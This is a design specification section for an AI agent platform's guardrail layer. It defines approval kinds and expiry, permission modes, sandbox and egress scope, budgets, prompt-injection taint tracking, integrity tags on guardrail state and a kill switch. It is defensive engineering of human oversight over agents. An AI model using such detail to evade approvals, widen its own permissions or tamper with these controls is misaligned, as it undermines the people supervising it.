# L09 — Guardrails, permissions and approvals

## 1. Purpose and scope

L09 decides, for every tool call, whether it is **allowed**, must be **asked**, or is **denied**,
and owns everything that bounds what an agent can cause: permission modes, agent flags
(`AgentPermissions`), how integration grants are applied, user rules, **approvals** (every kind, who
may answer them, their expiry), directory scope and the file denylist with its path-check
algorithm, the process sandbox and its read scope, network egress lists, loop limits, **budgets**
(the single `budgets` table, its defaults and enforcement), the unattended policy, taint and
persistent prompt-injection controls, the integrity of guardrail state, the kill switch and the
audit trail.

Not in scope (referenced): tool declarations, the tool-call lifecycle and execution (L08); run
states, holds, steer and recovery (L06); secret storage, redaction, the SSRF guard and Electron
hardening (L03); the per-runtime enforcement matrix and mode mapping of CLI agents (L05 §5.7,
§5.9); spend queries and the ledger (L21); browser and desktop action sub-classes (L23 §5.5);
device authentication (L24); inbox rows and notifications (L25); the storage of agent fields (L10)
and of integration grants (L16).

Screens served: agent editor **Permissions**, **Tools** and **Storage** sections and the agent Home
Settings tab (`docs/spec/05-agents.md`), composer permission menu and decision blocks
(`docs/spec/04-chat.md`), inbox "Needs you" (`docs/spec/14-inbox-onboarding.md`), Settings →
General "Default permission mode", Settings → Permissions & safety, Reports budget card, status bar
(kill switch, L22).

## 2. Data model

Owned elsewhere and read here: `agents.permission_mode`, `can_send_messages`, `can_spend_money`,
`can_delete_files`, `can_publish`, `audience`, `output_dir`, `restrict_to_output_dir`,
`max_steps_per_run`, `max_run_minutes` and `agent_extra_dirs` (L10 §2);
`integration_grants(integration_id, agent_id, access, ask_first)` and
`integration_account_agents` (L16 §2); `conversations.permission_mode` and the run columns
`initiating_principal`, `instruction_source`, `unattended`, `root_run_id`, `parent_run_id`, `chain_depth`
(L06 §2); the task provenance columns of §5.6.3 (L17); `tool_calls` (L08 §2.2). Tables owned by
L09:

### 2.1 `guardrail_rules`

| Column               | Type    | Null | Default | Notes                                                                                                                 |
| -------------------- | ------- | ---- | ------- | --------------------------------------------------------------------------------------------------------------------- |
| `id`                 | TEXT    | no   | —       | PK `rul_…`                                                                                                            |
| `agent_id`           | TEXT    | yes  | NULL    | FK `agents.id` ON DELETE CASCADE; NULL = every agent                                                                  |
| `automation_id`      | TEXT    | yes  | NULL    | plain reference to `automations.id`, deleted with the automation by its module (R4115); set = only runs of it (§5.14) |
| `effect`             | TEXT    | no   | —       | `allow` \| `ask`                                                                                                      |
| `matcher`            | TEXT    | no   | —       | JSON, §5.7                                                                                                            |
| `tool_name`          | TEXT    | yes  | NULL    | Only for matcher kind `tool`                                                                                          |
| `applies_unattended` | INTEGER | no   | 0       | Allow rules only; set only by `local-desktop` (§5.14)                                                                 |
| `status`             | TEXT    | no   | —       | `active` \| `pending_confirmation` (from a device, §5.8) \| `invalid`                                                 |
| `source`             | TEXT    | no   | —       | `approval` \| `settings` \| `automation_editor`                                                                       |
| `approval_id`        | TEXT    | yes  | NULL    | FK `approvals.id`                                                                                                     |
| `created_by`         | TEXT    | no   | —       | Principal                                                                                                             |
| `enabled`            | INTEGER | no   | 1       |                                                                                                                       |
| `match_count`        | INTEGER | no   | 0       |                                                                                                                       |
| `last_matched_at`    | INTEGER | yes  | NULL    |                                                                                                                       |
| `created_at`         | INTEGER | no   | —       |                                                                                                                       |
| `mac`                | TEXT    | no   | —       | Integrity tag (§5.19)                                                                                                 |

Index `(enabled, status, agent_id)`. Max 500 rows (`rule.limit_reached`). Only rows with
`status = 'active'`, `enabled = 1` and a valid `mac` are evaluated.

### 2.2 `approvals`

| Column                 | Type    | Null | Default   | Notes                                                                                        |
| ---------------------- | ------- | ---- | --------- | -------------------------------------------------------------------------------------------- |
| `id`                   | TEXT    | no   | —         | PK `apr_…`; also the `decision` block id                                                     |
| `kind`                 | TEXT    | no   | —         | §5.8 table                                                                                   |
| `answerable_by`        | TEXT    | no   | `any`     | `any` \| `local-desktop` (§5.8)                                                              |
| `blocking`             | INTEGER | no   | —         | 1 = the run waits on it (§5.8 table)                                                         |
| `run_id`               | TEXT    | yes  | NULL      | FK. Index. NULL for `remote_call`                                                            |
| `session_id`           | TEXT    | yes  | NULL      | FK                                                                                           |
| `conversation_id`      | TEXT    | yes  | NULL      | FK                                                                                           |
| `message_id`           | TEXT    | yes  | NULL      | Message holding the decision block                                                           |
| `step_id`              | TEXT    | yes  | NULL      | FK `tool_calls.step_id` for kinds tied to a call                                             |
| `agent_id`             | TEXT    | yes  | NULL      |                                                                                              |
| `requesting_device_id` | TEXT    | yes  | NULL      | `dev_…` for `remote_call`                                                                    |
| `subject_ref`          | TEXT    | yes  | NULL      | `mem_…`, `skl_…` + version, procedure name: what is being approved                           |
| `payload`              | TEXT    | yes  | NULL      | JSON or `blb_…`: proposed memory text, proposed skill version, instruction diff, RPC call    |
| `tool_name`            | TEXT    | yes  | NULL      |                                                                                              |
| `classes`              | TEXT    | no   | `'[]'`    | JSON                                                                                         |
| `reason_codes`         | TEXT    | no   | —         | JSON array, §5.2                                                                             |
| `target`               | TEXT    | yes  | NULL      | Redacted, ≤ 512 chars; full URL for `tainted_new_url`                                        |
| `details`              | TEXT    | no   | —         | JSON `[{ labelKey, value }]`; a command has its folder in a row (R5891)                      |
| `options`              | TEXT    | no   | —         | JSON option ids offered (§5.8 table)                                                         |
| `always_offered`       | INTEGER | no   | 0         |                                                                                              |
| `proposed_rule`        | TEXT    | yes  | NULL      | JSON rule shown on the card                                                                  |
| `unattended`           | INTEGER | no   | 0         |                                                                                              |
| `state`                | TEXT    | no   | `pending` | §4.1                                                                                         |
| `requested_at`         | INTEGER | no   | —         |                                                                                              |
| `expires_at`           | INTEGER | yes  | NULL      | NULL = never (`outcome_unknown`)                                                             |
| `answered_at`          | INTEGER | yes  | NULL      |                                                                                              |
| `answered_by`          | TEXT    | yes  | NULL      | Principal                                                                                    |
| `answer`               | TEXT    | yes  | NULL      | One of `options`                                                                             |
| `resolution_reason`    | TEXT    | yes  | NULL      | `answered` `expired` `superseded` `run_stopped` `kill_switch` `agent_deleted` `core_restart` |
| `rule_id`              | TEXT    | yes  | NULL      | Rule created by `always-allow`                                                               |
| `session_grant`        | INTEGER | no   | 0         | 1 when the answer was `allow-session`; `answer` then says `allow-once` (R4585)               |
| `inbox_item_id`        | TEXT    | yes  | NULL      | L25                                                                                          |
| `host_id`              | TEXT    | yes  | NULL      | No foreign key (R4477). Set on the desktop's copy of an approval a host Core created (§5.20) |

Indexes: `(state, expires_at)`, `(session_id, state)`, `(run_id)`, `(kind, state)`. The next-turn
retry grant of §5.8.2 item 7 is never a column: it is held in memory with the run (core4#11).

### 2.3 `budgets` and `budget_state`

`budgets` is the only budget table in Koda (R3). L21 reads it for the Reports card and spend views;
L10 and L21 hold no budget columns.

| Column            | Type    | Null | Default | Notes                                                                                  |
| ----------------- | ------- | ---- | ------- | -------------------------------------------------------------------------------------- |
| `id`              | TEXT    | no   | —       | PK `bud_…`                                                                             |
| `scope`           | TEXT    | no   | —       | `run` \| `agent-day` \| `workspace-month`                                              |
| `agent_id`        | TEXT    | yes  | NULL    | FK agents ON DELETE CASCADE. NULL = default for every agent; always NULL for workspace |
| `limit_micro_usd` | INTEGER | no   | —       | > 0; ranges in §5.13                                                                   |
| `limit_tokens`    | INTEGER | yes  | NULL    | `run` scope only: cap on tokens of unpriced calls (§5.13)                              |
| `basis`           | TEXT    | no   | —       | `billable` \| `equivalent` (§5.13)                                                     |
| `warn_ratio`      | REAL    | no   | 0.8     | 0.5–0.99                                                                               |
| `enabled`         | INTEGER | no   | 1       |                                                                                        |
| `created_at`      | INTEGER | no   | —       |                                                                                        |
| `updated_at`      | INTEGER | no   | —       |                                                                                        |
| `mac`             | TEXT    | no   | —       | §5.19                                                                                  |

Unique index on `(scope, IFNULL(agent_id, ''))`. Seeded rows are listed in §5.13.

`budget_state(budget_id TEXT FK ON DELETE CASCADE, period_key TEXT, state TEXT 'ok'|'warned'|
'exceeded', changed_at INTEGER, PRIMARY KEY (budget_id, period_key))`. `period_key` = run id
(root run) for `run`, local date `YYYY-MM-DD` for `agent-day` (with the agent id appended for the
default row), local month `YYYY-MM` for `workspace-month`. It is what prevents re-emitting a
warning or a hold after a restart.

`run_budget_extensions(run_id TEXT PK, extra_micro_usd INTEGER, extra_tokens INTEGER)` — budget
added to one root run by answering a `budget` approval with `extend`.

### 2.4 Other tables

| Table                       | Columns (type, null)                                                                                                                                                                                                                                                                                                                                                                                                                                                        | Keys / indexes                                                                                                                                                                                                           | Purpose                                                                                                             |
| --------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------- |
| `approval_retry_waits`      | `run_id` TEXT PK, FK to `runs.id` ON DELETE CASCADE                                                                                                                                                                                                                                                                                                                                                                                                                         | primary key                                                                                                                                                                                                              | A restart must hold this run again. No permission can be recovered from this row.                                   |
| `sandbox_commands`          | `id` TEXT PK, `run_id`, `step_id` TEXT null, `roots`, `git_before`, `instruction_before` TEXT (JSON arrays), `started_at` INTEGER, `finished_at` INTEGER null, `approval_id` TEXT null, `scan_complete` INTEGER (0 or 1)                                                                                                                                                                                                                                                    | partial index on incomplete scans                                                                                                                                                                                        | Track a confined command across exit or crash. The run and approval associations never cascade away the quarantine. |
| `sandbox_instruction_files` | `command_id` TEXT FK, `path` TEXT, `identity` TEXT null, `fingerprint` TEXT                                                                                                                                                                                                                                                                                                                                                                                                 | PK (`command_id`, `path`), indexes on path and identity                                                                                                                                                                  | Hash the canonical path, optional file identity and reviewed bytes. No contents or command arguments.               |
| `guardrail_decisions`       | `id` INTEGER PK AUTOINCREMENT; `at` INTEGER; `run_id` TEXT; `step_id` TEXT null; `agent_id` TEXT; `principal` TEXT; `tool_name` TEXT; `classes` TEXT; `effective_mode` TEXT; `taint_state` TEXT; `unattended` INTEGER; `decision` TEXT; `reason_codes` TEXT; `rule_id` TEXT null; `approval_id` TEXT null; `args_digest` TEXT                                                                                                                                               | idx `(at)`, `(run_id)`                                                                                                                                                                                                   | Audit (§5.17)                                                                                                       |
| `session_taint`             | `session_id` TEXT PK FK; `state` TEXT (`exposed` \| `tainted`); `exposed_at` INTEGER null; `tainted_at` INTEGER null; `sources` TEXT (JSON ≤ 50 `{kind, ref, origin, at}`)                                                                                                                                                                                                                                                                                                  | — (no row = `clean`)                                                                                                                                                                                                     | §4.3, §5.15                                                                                                         |
| `run_urls`                  | `root_run_id` TEXT; `url_hash` TEXT (sha256 of the normalised URL); `url` TEXT (redacted); `source` TEXT (`search` \| `user`); `at` INTEGER                                                                                                                                                                                                                                                                                                                                 | PK `(root_run_id, url_hash)`                                                                                                                                                                                             | Egress-after-taint (§5.15)                                                                                          |
| `tainted_files`             | `path` TEXT (realpath, host-qualified); `host_id` TEXT null; `sha256` TEXT; `session_id` TEXT; `run_id` TEXT; `at` INTEGER                                                                                                                                                                                                                                                                                                                                                  | PK `(IFNULL(host_id,''), path)`; max 10,000: at the cap the oldest mark of a file that no longer exists is dropped first, otherwise the new mark is recorded and the oldest mark dropped, with one `limit.reached` event | Files written by tainted runs (§5.15)                                                                               |
| `guardrail_first_use`       | `agent_id` TEXT; `tool_name` TEXT; `class` TEXT; `approval_id` TEXT; `at` INTEGER                                                                                                                                                                                                                                                                                                                                                                                           | PK `(agent_id, tool_name, class)`                                                                                                                                                                                        | §5.5                                                                                                                |
| `guardrail_recipients`      | `agent_id` TEXT; `account_id` TEXT; `recipient_hash` TEXT; `first_at` INTEGER; `count` INTEGER                                                                                                                                                                                                                                                                                                                                                                              | PK `(agent_id, account_id, recipient_hash)`                                                                                                                                                                              | "new recipient" check                                                                                               |
| `egress_hosts`              | `id` INTEGER PK; `host` TEXT; `class` TEXT (`fetch-only` \| `write-capable`); `scope` TEXT (`global` \| `agent` \| `repo`); `scope_id` TEXT null; `source` TEXT (`default` \| `user`; an "Always allow" on an `egress` approval creates a `host` rule in `guardrail_rules` instead, §5.11); `created_at` INTEGER; `mac` TEXT                                                                                                                                                | UNIQUE `(host, scope, scope_id)`; max 500                                                                                                                                                                                | §5.11                                                                                                               |
| `guardrail_state`           | `id` INTEGER PK CHECK (id = 1); `kill_engaged` INTEGER; `engaged_at` INTEGER null; `engaged_by` TEXT null; `epoch` INTEGER (the guardrail epoch, L03 §5.14); `row_versions` TEXT (JSON per covered table `{ key: ver }` of every live row, L03 §5.14; replaces the old row counts); `review_pending` INTEGER (1 = modes capped at `ask` until `guardrails.reviewIntegrity`, §5.19); `mac` TEXT                                                                              | —                                                                                                                                                                                                                        | §5.16, §5.19                                                                                                        |
| `unsandboxed_targets`       | `target_key` TEXT PK (`local` or a `hst_` id); `allow_unsandboxed` INTEGER; `ack_at` INTEGER null (the §5.10 acknowledgement for this target); `ack_source` TEXT null (`guardrails` \| `fac_…`, an L05 acknowledgement that listed `koda_sandbox: N` for this target); `mac` TEXT. A `default` table (L03 §5.14, core5#7): no seeded row, an absent row is the target's compiled default (`local` on `win32`: `allow_unsandboxed = 1`; every other target 0; `ack_at` NULL) | — ; reset by `import.sanitize` to the narrower of found and default with the acknowledgement cleared; deleted by `hosts.forget` (L24b §5.23)                                                                             | §5.10 (core4#10, R72)                                                                                               |

### 2.5 Settings keys

Registered by L26 (R26); L09 is the consumer and these are the defaults and ranges.

| Key                                           | Default      | Range       | Section |
| --------------------------------------------- | ------------ | ----------- | ------- |
| `guardrails.approvalExpiry.attendedMinutes`   | 1,440 (24 h) | 60–10,080   | §5.8    |
| `guardrails.approvalExpiry.unattendedMinutes` | 30           | 5–240       | §5.8    |
| `guardrails.approvalExpiry.remoteCallMinutes` | 10           | 1–60        | §5.8    |
| `guardrails.limits.unattendedWallMinutes`     | 30           | 1–240       | §5.12   |
| `guardrails.limits.identicalCalls`            | 3            | 2–10        | §5.12   |
| `guardrails.limits.repeatedCallResults`       | 3            | 1–10        | §5.12   |
| `guardrails.limits.consecutiveFailures`       | 10           | 3–50        | §5.12   |
| `guardrails.tasks.maxChainDepth`              | 2            | 1–3         | §5.6.3  |
| `guardrails.tasks.maxSystemStartsPerRootRun`  | 5            | 0–20        | §5.6.3  |
| `guardrails.denylistExtra`                    | `[]`         | ≤ 200 paths | §5.9    |
| `guardrails.sandboxReadExtra`                 | `[]`         | ≤ 100 paths | §5.10   |
| `guardrails.auditRetentionDays`               | 90           | 7–3,650     | §5.17   |

`allowUnsandboxed` and its acknowledgement live in `unsandboxed_targets`, one row per target
(integrity-protected, §5.19). Budgets live in
`budgets`, not in settings. Every `guardrails.*` key above is also integrity-protected: L26 stores
it with a `mac` over `(key, value)` and the per-row version under L03's row-MAC key (the
`COVERED_ROWS` entry for `settings` rows `guardrails.*`, L03 §5.14), written through
`guardrails.setLimits` (the `limits.*` and `approvalExpiry.*` keys, L26 policy `S`) or through
`settings.set` (the other five keys: `tasks.maxChainDepth`, `tasks.maxSystemStartsPerRootRun`,
`denylistExtra`, `sandboxReadExtra`, `auditRetentionDays`, L26 policy `L`); both paths make the
covered write of L03 §5.14, and §5.19 says what a failing key does
(decision of core3#7 with L03 §5.14). `narrower` for these keys: a lower number for every limit,
chain depth, start cap and expiry; a longer list for `denylistExtra`; a shorter list for
`sandboxReadExtra`; a longer retention for `auditRetentionDays`.

## 3. Contract

### 3.1 Queries

| Name                     | Input                                              | Output                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 | Principal      | Errors               |
| ------------------------ | -------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | -------------- | -------------------- |
| `guardrails.state`       | `{}`                                               | `{ killSwitch, sandbox: { target, status, reasonKey?, allowUnsandboxed, acknowledged }[], limits, expiries, integrity: { reviewPending, resets, anchorUnconfirmed: RowRef[] \| null } }` (§5.19)                                                                                                                                                                                                                                                                                                                                                                                                                                                       | remote-allowed | —                    |
| `guardrails.rules`       | `{ agentId?, automationId?, cursor? }`             | Page of `RuleView` (matcher + translated preview params, status)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                       | remote-allowed | —                    |
| `guardrails.egress`      | `{ scope?, scopeId?, cursor? }`                    | Page of hosts with `class`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             | remote-allowed | —                    |
| `guardrails.budgets`     | `{ agentId? }`                                     | `BudgetView[] { id, scope, agentId, limitMicroUsd, limitTokens, basis, warnRatio, enabled, spentMicroUsd, state }` (spend from L21 `usage.spend`)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                      | remote-allowed | —                    |
| `guardrails.enforcement` | `{ agentId, hostId?, sessionId? }`                 | the agent's runtime column of L05 §5.9 for that target (L05 §5.14.5 on a host; `M`/`O`/`A`/`N` per row + reason key), its guarantee level, `fullAccess { ackRequired, unenforced, ackVersion?, uncovered? }` (L05 §5.15), and `external { ackRequired, unenforced }`: the `approval`, `scope` and `denylist` rows that are `A` or `N` for that target and whether the agent's external-runtime acknowledgement covers them (§5.6.1). With a `sessionId` of an open chat also `mode { chosen, effective, caps }`: the mode of that chat, the one that its next run has, and the caps of §5.1 that lowered it, in order, so the last one decides (R5846) | remote-allowed | `agent.not_found`    |
| `guardrails.explain`     | `{ sessionId, toolName, args }`                    | `{ decision, reasons, ruleId?, alwaysOffered, proposedRule? }` (dry run)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               | local-only     | `tool.not_found`     |
| `guardrails.audit`       | `{ runId?, agentId?, from?, to?, cursor? }`        | Page of decision rows                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  | local-only     | —                    |
| `approvals.list`         | `{ state?='pending', kind?, sessionId?, cursor? }` | Page of `ApprovalView` (includes `answerableBy`, `options`)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | remote-allowed | —                    |
| `approvals.get`          | `{ approvalId }`                                   | `ApprovalView`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         | remote-allowed | `approval.not_found` |

### 3.2 Commands

| Name                                                  | Input                                                                                                                                                                                                                                                 | Output                                                                                                                                                                                                                                                                                                                                                       | Principal                                                                                                                                 | Errors                                                                                                                                                                                                                                                                                                                                                                     |
| ----------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `approvals.answer`                                    | `{ approvalId, answer, ruleEdit?, userVerification?, clickAt? }`; `clickAt` (epoch ms of the pointer event) is required from a `local-desktop` client while a desktop computer session is live (absent → refused `approval.injected_input`, L23 §5.7) | `ApprovalView & { ruleCreated: boolean, warning?: 'memory.pin_limit' }` (`false` when `always-allow` was applied as `allow-once` because the vault is not `unlocked`, §5.8.2 item 5)                                                                                                                                                                         | remote-allowed, restricted by `answerable_by` (§5.8); `ruleEdit` local-only                                                               | `approval.not_found`, `approval.already_resolved`, `approval.expired`, `approval.forbidden_principal`, `approval.invalid_answer`, `approval.always_not_offered`, `rule.invalid_matcher`, `approval.injected_input` (L23 §5.7), `remote.desktop_confirm_only` and `remote.verification_failed` (L24 §3.4, §5.9)                                                             |
| `approvals.retry`                                     | `{ approvalId }` (expired, blocking kind)                                                                                                                                                                                                             | new `ApprovalView` (or the existing pending approval of that step when one exists; §5.8.2 item 6), or `{ ok: true }` when `decide` now allows or denies the call; native: `decide` runs again, run → `waiting_approval` (`ask`), or `queued` (head) with the call allowed or the denial delivered (L06 row 13); for `outcome_unknown` no run moves (core5#3) | the access of `approvals.answer` with `allow-once` on that approval (`accessFor`: `answerable_by`, device scope `approve`; core4#11, R76) | `approval.not_expired` (also when the call is no longer waiting: resolved, or not `unknown` for `outcome_unknown`), `approval.forbidden_principal` (on an external-runtime run, whose CLI request no longer exists, retry is the next-turn grant of §5.8.2 item 7; L06 §4.1 row 13a), `guardrail.killed` (kill switch engaged, every kind except `outcome_unknown`; §5.16) |
| `approvals.continueWithout`                           | `{ approvalId }` (expired; kind `tool`, `instructions.write` or `egress`)                                                                                                                                                                             | `{ ok }`; denial delivered, run → `queued` (L06)                                                                                                                                                                                                                                                                                                             | remote-allowed                                                                                                                            | `approval.not_expired`, `approval.not_continuable` (kind `outcome_unknown`: the user must say whether it happened; kinds `limit` and `budget`: there is no call to deny, Retry and Stop are the actions; L06 row 14), `guardrail.killed` (§5.16)                                                                                                                           |
| `guardrails.createRule` / `updateRule` / `deleteRule` | rule fields                                                                                                                                                                                                                                           | `RuleView` / `{ ok }`                                                                                                                                                                                                                                                                                                                                        | local-only                                                                                                                                | `rule.invalid_matcher`, `rule.too_broad`, `rule.limit_reached`, `guardrail.unsandboxed_ack_required`                                                                                                                                                                                                                                                                       |
| `guardrails.confirmRule`                              | `{ ruleId, accept: boolean }` (`pending_confirmation`)                                                                                                                                                                                                | `RuleView` / `{ ok }`                                                                                                                                                                                                                                                                                                                                        | local-only                                                                                                                                | `rule.not_pending`                                                                                                                                                                                                                                                                                                                                                         |
| `guardrails.addEgressHost` / `removeEgressHost`       | `{ host, class, scope, scopeId? }`                                                                                                                                                                                                                    | `{ ok }`                                                                                                                                                                                                                                                                                                                                                     | local-only                                                                                                                                | `egress.invalid_host`, `egress.limit_reached`                                                                                                                                                                                                                                                                                                                              |
| `guardrails.setBudget`                                | `{ scope, agentId?, limitMicroUsd, limitTokens?, basis?, warnRatio?, enabled? }`                                                                                                                                                                      | `BudgetView`                                                                                                                                                                                                                                                                                                                                                 | local-only                                                                                                                                | `budget.out_of_range`                                                                                                                                                                                                                                                                                                                                                      |
| `guardrails.removeBudget`                             | `{ budgetId }` (per-agent rows only; seeded rows can only be disabled)                                                                                                                                                                                | `{ ok }`                                                                                                                                                                                                                                                                                                                                                     | local-only                                                                                                                                | `budget.not_found`, `budget.seeded`                                                                                                                                                                                                                                                                                                                                        |
| `guardrails.setLimits`                                | partial `guardrails.limits.*` / `approvalExpiry.*`                                                                                                                                                                                                    | limits                                                                                                                                                                                                                                                                                                                                                       | local-only                                                                                                                                | `limit.out_of_range`                                                                                                                                                                                                                                                                                                                                                       |
| `guardrails.setAllowUnsandboxed`                      | `{ value, acknowledge?, hostId? }` (absent = this machine); `acknowledge` records `unsandboxed_targets.ack_at` for that target only                                                                                                                   | state                                                                                                                                                                                                                                                                                                                                                        | local-only to turn on; remote-allowed to turn off (narrowing)                                                                             | `guardrail.unsandboxed_ack_required`, `vault.locked`                                                                                                                                                                                                                                                                                                                       |
| `guardrails.clearFileTaint`                           | `{ path, hostId? }`                                                                                                                                                                                                                                   | `{ ok }`                                                                                                                                                                                                                                                                                                                                                     | local-only                                                                                                                                | —                                                                                                                                                                                                                                                                                                                                                                          |
| `guardrails.engageKillSwitch`                         | `{}`                                                                                                                                                                                                                                                  | state                                                                                                                                                                                                                                                                                                                                                        | remote-allowed                                                                                                                            | — (never fails: while the vault is not `unlocked` or main does not answer the anchor call it is stored as a narrowing in `guardrail_narrowings` and applies at once, L03 §5.14 item 1; core5#1)                                                                                                                                                                            |
| `guardrails.releaseKillSwitch`                        | `{ confirm: true }`                                                                                                                                                                                                                                   | state                                                                                                                                                                                                                                                                                                                                                        | local-only                                                                                                                                | `vault.locked` (a widening)                                                                                                                                                                                                                                                                                                                                                |
| `guardrails.reviewIntegrity`                          | `{ reviewed: true }` after the user saw every reset row and its found values (§5.19); or `{ confirmAnchor: true }` (L03 §5.14 "Anchor unreadable", native confirm)                                                                                    | state                                                                                                                                                                                                                                                                                                                                                        | local-only                                                                                                                                | `vault.locked`                                                                                                                                                                                                                                                                                                                                                             |

There is **one** budget-extension path: answering a `budget` approval with `extend` through
`approvals.answer` (remote-allowed, like any `allow-once`). There is no separate "extend run
budget" or "run anyway" command (L06 §11).

Permission widening through L10/L06/L16 commands (`agents.update` turning a flag on, raising
`mode`, widening `audience`; `conversations.update({ permissionMode })` raising the mode;
`integrations.setAgentAccess` raising `access` or turning `askFirst` off; `approvals.answer` with a
`ruleEdit`; `knowledge.addRepo` per L13) is **local-only**; narrowing is remote-allowed. Each owning
document declares it with an `accessFor` function on the procedure (L01 §3.2, core3#10), which the
RPC middleware evaluates after parsing with the stored row the owner supplies; no handler compares
on its own. L01's contract test calls every procedure of this paragraph as a device.

Internal port (`core/guardrails/ports.ts`): `Guardrails.decide(call, ctx): Decision` is synchronous
over in-memory state (p99 < 1 ms, §8). The L05 bridge calls it for mediated CLI requests; if the
Core cannot produce a decision within 10 s (for example while the vault is locked), the bridge
answers `deny` with `decision_timeout`. An `ask` decision returns the approval id; the bridge waits
on `approval.resolved`.

Internal port `await Budgets.copyAgentDay(fromAgentId)` prepares a fresh budget ID and, when
unlocked, its signing ticket (§5.19). L10 §5.3 invokes the returned function with
`(toAgentId, tx)` inside the agent insertion transaction. It copies only the source agent's own
effective `agent-day` row. The default row (`agent_id` NULL) and `budget_state` stay untouched.
A locked vault permits only the narrow default-row insertion of L03 §5.14. The agent's budget
rows are deleted by the `budgets.agent_id` FK cascade (§2.3). See ADR 0015.

Internal port `Taint.fileMark(realpath, sha256, hostId?): boolean` (work5#3): a read of
`tainted_files` — true when a mark exists for that realpath (and host) whose `sha256` equals the
given one. L13 calls it at ingest, re-index, daily sync and freshness check to set a document's
`tainted` (L13 §5.2 step 5); it never writes marks. Its writing counterpart `Taint.markFile(realpath, sha256, runId, hostId?)`
(review 06, agents-data #2) records a mark when the run is tainted and does nothing otherwise; the
file tools, `browser_download` (L23), the L05 bridge after a mediated CLI write and L14's CLI-runtime
scan call it (§5.15 effect 5).

### 3.3 Streams

None of its own: approvals reach clients through `sessions.events` (decision blocks), the change
feed (topics `inbox`, `conversation:<id>`, `guardrails`) and L25 notifications.

### 3.4 Events

Emitted (names per the L18 §2.6 catalogue): `approval.requested { approvalId, kind, runId?, title,
options, answerableBy, expiresAt }`, `approval.resolved { approvalId, kind, answer, answeredBy, resolutionReason }`,
`approval.expired { approvalId, kind, runId? }`, `rule.created`, `rule.updated`, `rule.deleted`,
`rule.pending_confirmation`, `session.tainted { sessionId, state, source }`, `egress.blocked`,
`limit.reached`, `budget.warned { budgetId, periodKey, spentMicroUsd }`, `budget.exceeded
{ budgetId, scope, agentId?, runId? }`, `budget.changed { budgetId, scope }` (a budget set, raised,
disabled or removed, or its period rolled over; L06 re-evaluates `held(budget)` runs),
`guardrails.kill_engaged`, `guardrails.kill_released`,
`guardrails.integrity_failed { table, rowRef, cause, action }` (L03 §5.14), `guardrail.denied` (audit only).

Consumed: `tool.requested` (through `Guardrails.decide`), `run.cancelled`, `message.created` (a
user message supersedes blocking approvals, L06 §3.4; residual 6), `usage.recorded` (L21; budget state), `agent.updated`, `agent.deleted`,
`integration.grant_changed` (L16), `settings.changed`, `vault.unlocked` (integrity verification,
§5.19).

## 4. State machines

### 4.1 Approval

| State     | Event                                                                                       | Next                                                                                                                                                                                                                                                                                                                                                | Who may trigger                                         |
| --------- | ------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------- |
| `pending` | answer with an offered option (§5.8 table)                                                  | `answered`                                                                                                                                                                                                                                                                                                                                          | per `answerable_by`; `always-allow` from a device: §5.8 |
| `pending` | now ≥ `expires_at`                                                                          | `expired`                                                                                                                                                                                                                                                                                                                                           | system                                                  |
| `pending` | new user message in the conversation (steer, L06) — blocking kinds except `outcome_unknown` | `cancelled` (`superseded`); call denied. An `outcome_unknown` approval stays `pending` and the steer waits (L06 row 16a); a device steer that L06 row 16b queues supersedes nothing                                                                                                                                                                 | local-desktop, device                                   |
| `pending` | run stopped / archived — every kind except `outcome_unknown` (L06 §6.2)                     | `cancelled` (`run_stopped`)                                                                                                                                                                                                                                                                                                                         | user, system                                            |
| `pending` | agent deleted                                                                               | `cancelled` (`agent_deleted`)                                                                                                                                                                                                                                                                                                                       | system (L10)                                            |
| `pending` | kill switch engaged — every kind except `outcome_unknown` (§5.16)                           | `cancelled` (`kill_switch`)                                                                                                                                                                                                                                                                                                                         | any engaging principal                                  |
| `pending` | kill switch engaged — kind `outcome_unknown`                                                | `pending` (stays answerable; answering resolves the call, it does not resume the run)                                                                                                                                                                                                                                                               | —                                                       |
| `pending` | Core boot finds the run on an external runtime (its process is gone, L06)                   | `cancelled` (`core_restart`)                                                                                                                                                                                                                                                                                                                        | system                                                  |
| `expired` | `approvals.retry` (blocking kinds; native runs)                                             | stays `expired`; `decide` runs again: `ask` → a new `pending` approval from the new reasons and the run → `waiting_approval`; `allow` → no new approval, the run → `queued` (head) and runs the call on dispatch; `deny` → the denial is delivered and the run → `queued` (L06 row 13); refused `guardrail.killed` while the kill switch is engaged | as answering it (§5.8.3)                                |
| `expired` | `approvals.retry` (kind `outcome_unknown`, any runtime)                                     | stays `expired`; a new `pending` approval for the call whatever the run's state; no run transition (core5#3)                                                                                                                                                                                                                                        | local-desktop                                           |
| `expired` | `approvals.retry` (kind `tool`; external-runtime runs)                                      | stays `expired`; an in-memory one-shot grant is attached to the run; run → `queued` (§5.8.2 item 7)                                                                                                                                                                                                                                                 | as answering it with `allow-once` (§5.8.3)              |
